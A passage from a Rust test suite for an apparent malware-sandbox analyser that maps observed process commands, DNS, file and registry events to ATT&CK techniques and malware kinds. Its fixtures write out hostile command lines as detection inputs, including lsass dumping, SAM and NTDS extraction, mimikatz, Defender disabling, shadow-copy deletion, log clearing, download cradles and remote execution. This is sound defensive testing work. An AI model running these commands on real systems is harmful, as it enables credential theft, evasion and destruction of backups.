                "certutil.exe",
                Some("certutil.exe /decode a.b64 a.exe"),
            ),
            process(105, 100, "bitsadmin.exe", Some("bitsadmin.exe -create job")),
            process(
                106,
                100,
                "wmic.exe",
                Some("wmic.exe process call create \"cmd.exe /c calc\""),
            ),
            process(
                107,
                100,
                "powershell.exe",
                Some("powershell -c \"iwr http://example.test/a\""),
            ),
            process(
                108,
                100,
                "powershell.exe",
                Some("powershell -c \"irm http://example.test/api\""),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec![
                "T1105", "T1105", "T1105", "T1140", "T1197", "T1047", "T1105", "T1105"
            ]
        );
    }

    #[test]
    fn curl_and_wget_downloads_are_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "powershell.exe",
                Some("powershell -c \"curl http://example.test/a\""),
            ),
            process(
                102,
                100,
                "powershell.exe",
                Some("powershell -c \"wget http://example.test/b\""),
            ),
            process(
                103,
                100,
                "curl.exe",
                Some("curl.exe -L http://example.test/c -o c.exe"),
            ),
            process(104, 100, "wget.exe", Some("wget.exe http://example.test/d")),
            process(105, 100, "curl.exe", Some("curl.exe --version")),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec!["T1105", "T1105", "T1105", "T1105"]
        );
    }

    #[test]
    fn dga_nxdomain_burst_is_observed() {
        let events: Vec<SandboxEtwEvent> = (0..10)
            .map(|index| {
                etw_at(
                    "dns-query",
                    5,
                    &format!("dga{index}.invalid (status 9003)"),
                    index * 500,
                )
            })
            .collect();

        let findings = analyze_network(&events, &[], true);

        assert_eq!(techniques(&findings), vec!["T1568.002"]);
        assert!(findings[0].detail.contains("10 unique NXDOMAIN"));
    }

    #[test]
    fn dns_tunneling_is_described() {
        let events = vec![
            etw(
                "dns-query",
                5,
                &format!("{}.tunnel.example.com (status 0)", "a".repeat(48)),
            ),
            etw(
                "dns-query",
                5,
                &format!("{}.tunnel.example.com (status 0)", "b".repeat(45)),
            ),
            etw(
                "dns-query",
                5,
                &format!("{}.tunnel.example.com (status 0)", "c".repeat(52)),
            ),
            etw("dns-query", 5, "www.example.com -> 1.2.3.4"),
        ];

        let findings = analyze_network(&events, &[], true);

        assert_eq!(techniques(&findings), vec!["T1071.004"]);
        assert!(findings[0].detail.contains("3 distinct long queries"));
    }

    #[test]
    fn repeated_long_queries_are_not_tunneling() {
        let name = format!("{}.tunnel.example.com (status 0)", "a".repeat(48));
        let events = vec![
            etw("dns-query", 5, &name),
            etw("dns-query", 5, &name),
            etw("dns-query", 5, &name),
        ];

        let findings = analyze_network(&events, &[], true);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn short_or_few_dns_queries_are_not_tunneling() {
        let events = vec![
            etw(
                "dns-query",
                5,
                &format!("{}.tunnel.example.com (status 0)", "a".repeat(48)),
            ),
            etw(
                "dns-query",
                5,
                &format!("{}.tunnel.example.com (status 0)", "b".repeat(48)),
            ),
            etw("dns-query", 5, "short.example.com -> 1.2.3.4"),
        ];

        let findings = analyze_network(&events, &[], true);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn recovery_variants_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "wmic.exe", Some("wmic shadowcopy delete")),
            process(
                102,
                100,
                "wbadmin.exe",
                Some("wbadmin delete systemstatebackup -quiet"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1490", "T1490"]);
    }

    #[test]
    fn few_duplicate_or_successful_dns_queries_are_not_dga() {
        let few: Vec<SandboxEtwEvent> = (0..9)
            .map(|index| {
                etw_at(
                    "dns-query",
                    5,
                    &format!("dga{index}.invalid (status 9003)"),
                    index * 500,
                )
            })
            .collect();
        assert!(analyze_network(&few, &[], true).is_empty());

        let spread: Vec<SandboxEtwEvent> = (0..10)
            .map(|index| {
                etw_at(
                    "dns-query",
                    5,
                    &format!("spread{index}.invalid (status 9003)"),
                    index * 2000,
                )
            })
            .collect();
        assert!(
            analyze_network(&spread, &[], true).is_empty(),
            "ten names spread over 18 s are not a burst"
        );

        let duplicates: Vec<SandboxEtwEvent> = (0..10)
            .map(|index| etw_at("dns-query", 5, "same.invalid (status 9003)", index * 500))
            .collect();
        assert!(analyze_network(&duplicates, &[], true).is_empty());

        let successful: Vec<SandboxEtwEvent> = (0..10)
            .map(|index| {
                etw_at(
                    "dns-query",
                    5,
                    &format!("ok{index}.invalid -> 1.2.3.4"),
                    index * 500,
                )
            })
            .collect();
        assert!(analyze_network(&successful, &[], true).is_empty());
    }

    #[test]
    fn direct_ip_connection_without_dns_is_observed() {
        let connections = vec![
            connection("8.8.8.8:443", 100),
            connection("8.8.8.8:443", 100),
        ];

        let findings = analyze_network(&[], &connections, true);

        assert_eq!(techniques(&findings), vec!["T1071"]);
        assert!(findings[0].detail.contains("8.8.8.8"));
        assert!(findings[0].detail.contains("pid 100"));
    }

    #[test]
    fn resolved_and_private_connections_are_not_direct_ip() {
        let events = vec![etw("dns-query", 5, "example.test -> 8.8.8.8")];
        let connections = vec![
            connection("8.8.8.8:443", 100),
            connection("127.0.0.1:80", 100),
            connection("10.0.0.1:80", 100),
            connection("192.168.1.1:80", 100),
            connection("169.254.1.1:80", 100),
            connection("[::1]:80", 100),
        ];

        let findings = analyze_network(&events, &connections, true);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn network_rules_require_dns_telemetry() {
        let connections = vec![connection("8.8.8.8:443", 100)];

        let findings = analyze_network(&[], &connections, false);

        assert!(findings.is_empty());
    }

    #[test]
    fn connections_outside_the_sample_tree_are_not_direct_ip() {
        let connections = vec![connection("9.9.9.9:443", 200)];

        let findings = analyze_network(&[], &connections, true);

        assert!(findings.is_empty());
    }

    #[test]
    fn an_smb_scan_needs_three_distinct_hosts() {
        let connections = vec![
            connection("203.0.113.10:445", 100),
            connection("203.0.113.11:445", 100),
            connection("203.0.113.12:135", 100),
            connection("203.0.113.10:139", 100),
        ];

        let findings = analyze_network(&[], &connections, false);

        assert_eq!(techniques(&findings), vec!["T1046"]);
        assert!(findings[0].detail.contains("3 distinct hosts"));
        assert!(findings[0].detail.contains("203.0.113.12:135"));

        let two = vec![
            connection("203.0.113.10:445", 100),
            connection("203.0.113.11:445", 100),
        ];
        assert!(analyze_network(&[], &two, false).is_empty());
    }

    #[test]
    fn one_smb_host_on_three_ports_is_not_a_scan() {
        let connections = vec![
            connection("203.0.113.10:445", 100),
            connection("203.0.113.10:139", 100),
            connection("203.0.113.10:135", 100),
        ];

        assert!(analyze_network(&[], &connections, false).is_empty());
    }

    #[test]
    fn bracketed_ipv6_smb_hosts_are_parsed() {
        let connections = vec![
            connection("[2001:db8::1]:445", 100),
            connection("[2001:db8::2]:445", 100),
            connection("[2001:db8::3]:139", 100),
            connection("[::1]:445", 100),
        ];

        let findings = analyze_network(&[], &connections, false);

        assert_eq!(techniques(&findings), vec!["T1046"]);
        assert!(findings[0].detail.contains("[2001:db8::3]:139"));
    }

    #[test]
    fn a_blocked_scan_in_synsent_is_not_claimed() {
        let synsent = |remote: &str| SandboxConnection {
            remote: remote.to_string(),
            pid: 100,
            state: "SynSent".to_string(),
            first_seen_ms: Some(0),
        };
        let connections = vec![
            synsent("203.0.113.10:445"),
            synsent("203.0.113.11:445"),
            synsent("203.0.113.12:135"),
        ];

        assert!(analyze_network(&[], &connections, false).is_empty());
    }

    #[test]
    fn a_scan_without_an_attributed_process_is_not_claimed() {
        let connections = vec![
            connection("203.0.113.10:445", 100),
            connection("203.0.113.11:445", 100),
            connection("203.0.113.12:135", 100),
        ];

        let findings = analyze_with_connections(
            &[],
            None,
            &[],
            &[],
            &[],
            &[],
            &[],
            &[],
            NetworkEvidence::new(&connections, false),
        );

        assert!(findings.is_empty());
    }

    #[test]
    fn smb_connections_outside_the_sample_tree_or_loopback_are_not_a_scan() {
        let connections = vec![
            connection("203.0.113.10:445", 200),
            connection("203.0.113.11:445", 200),
            connection("203.0.113.12:445", 200),
            connection("127.0.0.1:445", 100),
            connection("127.0.0.2:445", 100),
            connection("127.0.0.3:445", 100),
        ];

        assert!(analyze_network(&[], &connections, false).is_empty());
    }

    #[test]
    fn credential_dumping_is_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "procdump64.exe",
                Some("procdump64.exe -accepteula -ma lsass.exe C:\\lsass.dmp"),
            ),
            process(
                102,
                100,
                "rundll32.exe",
                Some(
                    "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\lsass.dmp full",
                ),
            ),
            process(
                103,
                100,
                "reg.exe",
                Some("reg.exe save HKLM\\SAM C:\\sam.hiv"),
            ),
            process(
                104,
                100,
                "ntdsutil.exe",
                Some("ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\ntds\" q q"),
            ),
            process(
                105,
                100,
                "mimikatz.exe",
                Some("mimikatz.exe \"sekurlsa::logonpasswords\""),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec![
                "T1003.001",
                "T1003.001",
                "T1003.002",
                "T1003.003",
                "T1003.001"
            ]
        );
    }

    #[test]
    fn defense_evasion_recovery_inhibition_and_log_clearing_are_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "powershell.exe",
                Some(
                    "powershell -c \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\"",
                ),
            ),
            process(
                102,
                100,
                "powershell.exe",
                Some("powershell -c \"Set-MpPreference -DisableRealtimeMonitoring $true\""),
            ),
            process(103, 100, "sc.exe", Some("sc.exe stop WinDefend")),
            process(
                104,
                100,
                "vssadmin.exe",
                Some("vssadmin.exe delete shadows /all /quiet"),
            ),
            process(
                105,
                100,
                "wbadmin.exe",
                Some("wbadmin.exe delete catalog -quiet"),
            ),
            process(
                106,
                100,
                "bcdedit.exe",
                Some("bcdedit.exe /set {default} recoveryenabled No"),
            ),
            process(107, 100, "wevtutil.exe", Some("wevtutil.exe cl Security")),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec![
                "T1562.001",
                "T1562.001",
                "T1562.001",
                "T1490",
                "T1490",
                "T1490",
                "T1070.001"
            ]
        );
    }

    #[test]
    fn benign_or_out_of_scope_commands_are_not_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "certutil.exe",
                Some("certutil.exe -hashfile a.exe SHA256"),
            ),
            process(102, 100, "bitsadmin.exe", Some("bitsadmin.exe /list")),
            process(103, 100, "vssadmin.exe", Some("vssadmin.exe list shadows")),
            process(104, 100, "reg.exe", Some("reg.exe query HKLM\\SAM /v Save")),
            process(105, 100, "sc.exe", Some("sc.exe query WinDefend")),
            process(106, 100, "wevtutil.exe", Some("wevtutil.exe qe Security")),
            process(
                107,
                100,
                "mshta.exe",
                Some("mshta.exe C:\\Users\\a\\local.hta"),
            ),
            process(
                108,
                100,
                "powershell.exe",
                Some("powershell -c \"Set-MpPreference -ExclusionPath C:\\Tools\""),
            ),
            process(
                109,
                100,
                "certutil.exe",
                Some("certutil.exe -urlcache * delete"),
            ),
            process(
                110,
                100,
                "powershell.exe",
                Some("powershell -c \"Write-Output firmware\""),
            ),
            process(
                111,
                100,
                "powershell.exe",
                Some("powershell -c \"Write-Output 'iwr'\""),
            ),
            process(
                200,
                0,
                "vssadmin.exe",
                Some("vssadmin.exe delete shadows /all /quiet"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn a_dropped_executable_is_observed_from_the_attributed_trace() {
        let events = vec![
            etw("file-create", 5, "C:\\Sandbox\\evil.exe"),
            etw("file-create", 5, "C:\\Sandbox\\notes.txt"),
            etw("file-open", 5, "C:\\Sandbox\\other.exe"),
            etw("file-create", 5, "C:\\Temp\\__PSScriptPolicyTest_abc.ps1"),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1105"]);
        assert!(findings[0].detail.contains("evil.exe"));
    }

    #[test]
    fn run_mru_and_run_services_are_not_run_keys() {
        let events = vec![
            etw(
                "registry-set",
                1,
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunMRU\\a",
            ),
            etw(
                "registry-set",
                1,
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunServices\\b",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert!(
            findings.is_empty(),
            "RunMRU and RunServices are not T1547.001"
        );
    }

    #[test]
    fn a_run_once_value_is_still_a_run_key() {
        let events = vec![etw(
            "registry-set",
            7,
            "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\VCD",
        )];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1547.001"]);
    }

    #[test]
    fn a_process_outside_the_sample_tree_is_not_observed() {
        let processes = vec![
            process(10, 0, "cmd.exe", None),
            process(
                20,
                0,
                "powershell.exe",
                Some("powershell -EncodedCommand ZQBjAGgAbwA="),
            ),
        ];

        let findings = analyze(&processes, Some(10), &[], &[], &[], &[]);

        assert!(findings.is_empty(), "only the sample tree is attributed");
    }

    fn file(path: &str) -> SandboxFileEvent {
        SandboxFileEvent {
            path: path.to_string(),
            created: true,
            ..SandboxFileEvent::default()
        }
    }

    fn modified(path: &str) -> SandboxFileEvent {
        SandboxFileEvent {
            path: path.to_string(),
            created: false,
            ..SandboxFileEvent::default()
        }
    }

    #[test]
    fn malware_kinds_need_combined_evidence() {
        assert!(malware_kinds(std::iter::empty::<&str>()).is_empty());

        let ransomware = malware_kinds(["T1486"]);
        assert_eq!(ransomware.len(), 1);
        assert_eq!(ransomware[0].kind, "ransomware");

        let stealer = malware_kinds(["T1003.001", "T1555.003"]);
        assert_eq!(stealer.len(), 1);
        assert_eq!(stealer[0].kind, "stealer");

        assert!(malware_kinds(["T1105"]).is_empty());
        let loader = malware_kinds(["T1105", "T1059.001"]);
        assert_eq!(loader.len(), 1);
        assert_eq!(loader[0].kind, "loader");

        assert!(malware_kinds(["T1046"]).is_empty());
        let worm = malware_kinds(["T1046", "T1021.002"]);
        assert_eq!(worm.len(), 1);
        assert_eq!(worm[0].kind, "worm");

        assert!(malware_kinds(["T1071.001"]).is_empty());
        let backdoor = malware_kinds(["T1071.001", "T1547.001"]);
        assert_eq!(backdoor.len(), 1);
        assert_eq!(backdoor[0].kind, "backdoor");

        let wiper = malware_kinds(["T1485"]);
        assert_eq!(wiper.len(), 1);
        assert_eq!(wiper[0].kind, "wiper");
    }

    #[test]
    fn malware_kinds_cover_every_alternative_and_dedup_evidence() {
        for (a, b) in [
            ("T1105", "T1059.001"),
            ("T1574.001", "T1218.011"),
            ("T1574.002", "T1204.002"),
        ] {
            let kinds = malware_kinds([a, b]);
            assert_eq!(kinds.len(), 1, "{a}+{b}");
            assert_eq!(kinds[0].kind, "loader");
        }
        for (a, b) in [("T1046", "T1021.002"), ("T1210", "T1570")] {
            let kinds = malware_kinds([a, b]);
            assert_eq!(kinds.len(), 1, "{a}+{b}");
            assert_eq!(kinds[0].kind, "worm");
        }
        for (a, b) in [
            ("T1071.001", "T1547.001"),
            ("T1095", "T1543.003"),
            ("T1571", "T1053.005"),
        ] {
            let kinds = malware_kinds([a, b]);
            assert_eq!(kinds.len(), 1, "{a}+{b}");
            assert_eq!(kinds[0].kind, "backdoor");
        }
        for id in ["T1003.001", "T1555.003", "T1552.001", "T1539"] {
            assert_eq!(malware_kinds([id])[0].kind, "stealer", "{id}");
        }
        for id in ["T1485", "T1561"] {
            assert_eq!(malware_kinds([id])[0].kind, "wiper", "{id}");
        }
        for id in [
            "T1105",
            "T1574.001",
            "T1059.001",
            "T1218.011",
            "T1204.002",
            "T1046",
            "T1210",
            "T1021.002",
            "T1570",
            "T1071.001",
            "T1095",
            "T1571",
            "T1547.001",
            "T1543.003",
            "T1053.005",
        ] {
            assert!(
                malware_kinds([id]).is_empty(),
                "{id} alone must not label a family"
            );
        }
        let kinds = malware_kinds(["T1486", "T1486.001", "T1490", "T1486"]);
        assert_eq!(kinds.len(), 1);
        assert_eq!(kinds[0].techniques, vec!["T1486", "T1486.001", "T1490"]);
    }

    #[test]
    fn volume_with_a_note_reports_only_t1486() {
        let mut files: Vec<SandboxFileEvent> = (0..250)
            .map(|index| file(&format!("C:\\Users\\a\\new{index}.dat")))
            .collect();
        files.extend((0..80).map(|index| modified(&format!("C:\\Users\\a\\mod{index}.dat"))));
        let deletes: Vec<SandboxEtwEvent> = (0..120)
            .map(|index| etw("file-delete", 5, &format!("C:\\Users\\a\\gone{index}.dat")))
            .collect();
        let mut noted = files.clone();
        noted.push(file("C:\\Users\\a\\Desktop\\@Please_Read_Me@.txt"));

        assert!(analyze(&[], None, &[], &[], &[], &files).is_empty());
        assert!(analyze(&[], None, &deletes, &[], &[], &[]).is_empty());
        assert_eq!(
            techniques(&analyze(&[], None, &deletes, &[], &[], &noted)),
            vec!["T1486"]
        );
    }

    #[test]
    fn two_ransomware_extensions_are_not_enough() {
        let two = vec![file("C:\\Users\\a\\x.WnCrY"), file("C:\\Users\\a\\y.wncry")];
        assert!(analyze(&[], None, &[], &[], &[], &two).is_empty());
    }

    #[test]
    fn ransomware_extensions_and_notes_are_observed() {
        let files = vec![
            file("C:\\Users\\a\\x.wncry"),
            file("C:\\Users\\a\\y.wncry"),
            file("C:\\Users\\a\\z.wncry"),
        ];

        let findings = analyze(&[], None, &[], &[], &[], &files);

        assert_eq!(techniques(&findings), vec!["T1486"]);
        assert!(findings[0].detail.contains("3 file"));

        let note = vec![file("C:\\Users\\a\\@Please_Read_Me@.txt")];
        let findings = analyze(&[], None, &[], &[], &[], &note);
        assert_eq!(techniques(&findings), vec!["T1486"]);
        assert!(findings[0].detail.contains("ransom note"));
    }

    #[test]
    fn file_volume_alone_is_not_impact() {
        let modified_files: Vec<SandboxFileEvent> = (0..30)
            .map(|index| modified(&format!("C:\\Users\\a\\doc{index}.dat")))
            .collect();
        assert!(analyze(&[], None, &[], &[], &[], &modified_files).is_empty());

        let created_files: Vec<SandboxFileEvent> = (0..150)
            .map(|index| file(&format!("C:\\Users\\a\\new{index}.dat")))
            .collect();
        assert!(analyze(&[], None, &[], &[], &[], &created_files).is_empty());

        let deletes: Vec<SandboxEtwEvent> = (0..40)
            .map(|index| etw("file-delete", 5, &format!("C:\\Users\\a\\gone{index}.dat")))
            .collect();
        assert!(analyze(&[], None, &deletes, &[], &[], &[]).is_empty());
    }

    #[test]
    fn cached_creations_and_deletions_are_not_behavior() {
        let creates = vec![etw(
            "file-create",
            5,
            "C:\\Users\\a\\AppData\\Local\\Packages\\X\\evil.dll",
        )];
        assert!(analyze(&[], None, &creates, &[], &[], &[]).is_empty());

        let deletes: Vec<SandboxEtwEvent> = (0..30)
            .map(|index| {
                etw(
                    "file-delete",
                    5,
                    &format!("C:\\Users\\a\\AppData\\Local\\Microsoft\\Edge\\Cache\\f{index}.dat"),
                )
            })
            .collect();
        assert!(analyze(&[], None, &deletes, &[], &[], &[]).is_empty());
    }

    #[test]
    fn a_single_locked_file_is_not_enough() {
        let files = vec![file("C:\\Users\\a\\x.locked")];

        let findings = analyze(&[], None, &[], &[], &[], &files);

        assert!(findings.is_empty());
    }

    #[test]
    fn a_single_technique_is_capped() {
        let events: Vec<SandboxEtwEvent> = (0..60)
            .map(|index| etw("file-create", 5, &format!("C:\\Sandbox\\drop{index}.exe")))
            .collect();

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(findings.len(), MAX_PER_TECHNIQUE);
    }

    #[test]
    fn the_global_cap_still_applies_across_techniques() {
        let mut events: Vec<SandboxEtwEvent> = Vec::new();
        events.extend(
            (0..60).map(|index| etw("file-create", 5, &format!("C:\\Sandbox\\drop{index}.exe"))),
        );
        events.extend((0..60).map(|index| {
            etw(
                "registry-set",
                5,
                &format!("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\VCD{index}"),
            )
        }));
        events.extend((0..60).map(|index| {
            etw(
                "registry-set",
                5,
                &format!("HKCU\\Software\\Classes\\CLSID\\{{{index}}}\\InprocServer32"),
            )
        }));
        events.extend((0..60).map(|index| {
            etw(
                "registry-set",
                5,
                &format!(
                    "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\vcd{index}.exe\\Debugger"
                ),
            )
        }));
        events.extend((0..60).map(|index| {
            etw(
                "registry-set",
                5,
                &format!(
                    "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\VCD{index}\\DisableAntiSpyware"
                ),
            )
        }));

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(findings.len(), MAX_FINDINGS);
        let mut counts: HashMap<&str, usize> = HashMap::new();
        for technique in techniques(&findings) {
            *counts.entry(technique).or_default() += 1;
        }
        assert!(counts.values().all(|count| *count <= MAX_PER_TECHNIQUE));
    }

    #[test]
    fn ransomware_survives_a_full_event_list() {
        let mut events: Vec<SandboxEtwEvent> = (0..60)
            .map(|index| etw("file-create", 5, &format!("C:\\Sandbox\\drop{index}.exe")))
            .collect();
        events.extend((0..60).map(|index| {
            etw(
                "registry-set",
                5,
                &format!("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\VCD{index}"),
            )
        }));
        events.extend(
            (0..30).map(|index| etw("file-delete", 5, &format!("C:\\Users\\a\\gone{index}.dat"))),
        );
        let files = vec![file("C:\\Users\\a\\Desktop\\@Please_Read_Me@.txt")];

        let findings = analyze(&[], None, &events, &[], &[], &files);

        assert!(findings.len() <= MAX_FINDINGS);
        assert!(techniques(&findings).contains(&"T1486"));
        assert!(!techniques(&findings).contains(&"T1485"));
    }

    #[test]
    fn stuxnet_style_drops_and_service_keys_are_described() {
        let events = vec![
            etw(
                "file-create",
                7,
                r"C:\Sandbox\p\b\drive\C\Windows\System32\~WTR4141.tmp",
            ),
            etw(
                "file-create",
                7,
                r"C:\Sandbox\p\b\drive\C\Windows\System32\drivers\MrxNet.sys",
            ),
            etw(
                "registry-set",
                7,
                r"HKLM\SYSTEM\CurrentControlSet\Services\MrxNet\ImagePath",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);
        let techniques = techniques(&findings);

        assert!(techniques.contains(&"T1105"), "{findings:?}");
        assert!(techniques.contains(&"T1014"), "{findings:?}");
        assert!(techniques.contains(&"T1543.003"), "{findings:?}");
    }

    #[test]
    fn events_outside_the_sample_tree_are_ignored() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "child.exe", None),
        ];
        let events = vec![
            etw(
                "registry-set",
                999,
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\evil",
            ),
            etw(
                "registry-set",
                999,
                r"HKLM\SYSTEM\CurrentControlSet\Services\Evil",
            ),
            etw("file-create", 999, r"C:\Windows\System32\~WTR4141.tmp"),
            etw("file-create", 999, r"C:\Windows\System32\drivers\Evil.sys"),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn events_inside_the_sample_tree_are_kept() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "child.exe", None),
        ];
        let events = vec![
            etw(
                "registry-set",
                101,
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\evil",
            ),
            etw("file-create", 101, r"C:\Windows\System32\~WTR4141.tmp"),
            etw("file-create", 101, r"C:\Windows\System32\drivers\Evil.sys"),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);
        let techniques = techniques(&findings);

        assert!(techniques.contains(&"T1547.001"), "{findings:?}");
        assert!(techniques.contains(&"T1105"), "{findings:?}");
        assert!(techniques.contains(&"T1014"), "{findings:?}");
    }

    #[test]
    fn sandboxie_service_keys_are_not_sample_persistence() {
        let events = vec![
            etw(
                "registry-set",
                7,
                r"HKCU\MACHINE\SYSTEM\CurrentControlSet\Services\SbieSvc\SandboxedServices",
            ),
            etw(
                "registry-set",
                7,
                r"HKCU\MACHINE\SYSTEM\CurrentControlSet\Services\SbieDrv\ImagePath",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn service_creation_and_rundll32_from_user_paths_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "sc.exe",
                Some(r"sc.exe create MrxNet binPath= C:\Windows\System32\drivers\MrxNet.sys"),
            ),
            process(
                102,
                100,
                "rundll32.exe",
                Some(r"rundll32.exe C:\Users\a\AppData\Local\Temp\payload.dll,Start"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);
        let techniques = techniques(&findings);

        assert!(techniques.contains(&"T1543.003"), "{findings:?}");
        assert!(techniques.contains(&"T1218.011"), "{findings:?}");
    }

    #[test]
    fn a_trace_started_child_is_in_scope_without_a_process_entry() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![
            etw("process-start", 200, r"C:\Windows\System32\sc.exe"),
            etw(
                "registry-set",
                200,
                r"HKLM\SYSTEM\CurrentControlSet\Services\Evil\ImagePath",
            ),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert!(techniques(&findings).contains(&"T1543.003"), "{findings:?}");
    }

    #[test]
    fn service_mirror_and_defender_image_loads_are_not_behavior() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "powershell.exe", None),
        ];
        let events = vec![
            etw(
                "registry-create",
                101,
                r"HKCU\MACHINE\SYSTEM\CurrentControlSet\Services\cryptsvc",
            ),
            etw(
                "registry-set",
                101,
                r"HKCU\MACHINE\SYSTEM\CurrentControlSet\Services\cryptsvc\SBIE_CurrentState",
            ),
            etw(
                "registry-set",
                101,
                r"HKCU\MACHINE\SYSTEM\CurrentControlSet\Services\cryptsvc\SBIE_Win32ExitCode",
            ),
            etw(
                "image-load",
                101,
                r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MpOAV.dll",
            ),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn defender_exclusion_registry_keys_are_described() {
        let events = vec![
            etw(
                "registry-set",
                100,
                r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\a\AppData\Local\Temp",
            ),
            etw(
                "registry-set",
                100,
                r"HKLM\SOFTWARE\Microsoft\Windows Defender\ExclusionsBackup\Paths\x",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1562.001"]);
        assert_eq!(findings[0].title, "Defender exclusion key");
    }

    #[test]
    fn discovery_commands_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "whoami.exe", Some("whoami.exe /all")),
            process(102, 100, "net.exe", Some("net user /domain")),
            process(111, 100, "net1.exe", Some("net1 user /domain")),
            process(103, 100, "net.exe", Some(r"net view \\host")),
            process(104, 100, "nltest.exe", Some("nltest /domain_trusts")),
            process(105, 100, "nltest.exe", Some("nltest /dclist:corp")),
            process(106, 100, "systeminfo.exe", Some("systeminfo.exe")),
            process(107, 100, "tasklist.exe", Some("tasklist.exe")),
            process(108, 100, "netstat.exe", Some("netstat -ano")),
            process(109, 100, "ipconfig.exe", Some("ipconfig /all")),
            process(110, 100, "arp.exe", Some("arp -a")),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);
        let techniques = techniques(&findings);

        for technique in [
            "T1033", "T1087", "T1018", "T1482", "T1082", "T1057", "T1049", "T1016",
        ] {
            assert!(
                techniques.contains(&technique),
                "{technique} missing: {findings:?}"
            );
        }
    }

    #[test]
    fn lateral_movement_commands_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "net.exe", Some(r"net use Z: \\host\share")),
            process(102, 100, "mstsc.exe", Some("mstsc /v:host")),
            process(103, 100, "winrs.exe", Some("winrs -r:host cmd /c whoami")),
            process(104, 100, "psexec.exe", Some(r"psexec \\host cmd")),
            process(
                105,
                100,
                "sc.exe",
                Some(r"sc \\host create Evil binPath= C:\evil.exe"),
            ),
            process(
                106,
                100,
                "schtasks.exe",
                Some(r"schtasks /s host /create /tn x /tr x /sc once"),
            ),
            process(
                107,
                100,
                "cmd.exe",
                Some(r"cmd /c copy \\host\share\x.exe C:\x.exe"),
            ),
            process(
                108,
                100,
                "powershell.exe",
                Some(r"powershell -c Copy-Item \\host\share\x C:\x"),
            ),
            process(
                109,
                100,
                "xcopy.exe",
                Some(r"xcopy \\?\UNC\host\share\x C:\x"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);
        let techniques = techniques(&findings);

        for technique in ["T1021.001", "T1021.002", "T1021.006", "T1570", "T1053.005"] {
            assert!(
                techniques.contains(&technique),
                "{technique} missing: {findings:?}"
            );
        }
    }

    #[test]
    fn local_commands_are_not_lateral_movement() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "mstsc.exe", Some("mstsc")),
            process(102, 100, "winrs.exe", Some("winrs /?")),
            process(103, 100, "sc.exe", Some("sc query WinDefend")),
            process(104, 100, "schtasks.exe", Some("schtasks /query")),
            process(105, 100, "cmd.exe", Some(r"cmd /c copy C:\a C:\b")),
            process(106, 100, "net.exe", Some("net use")),
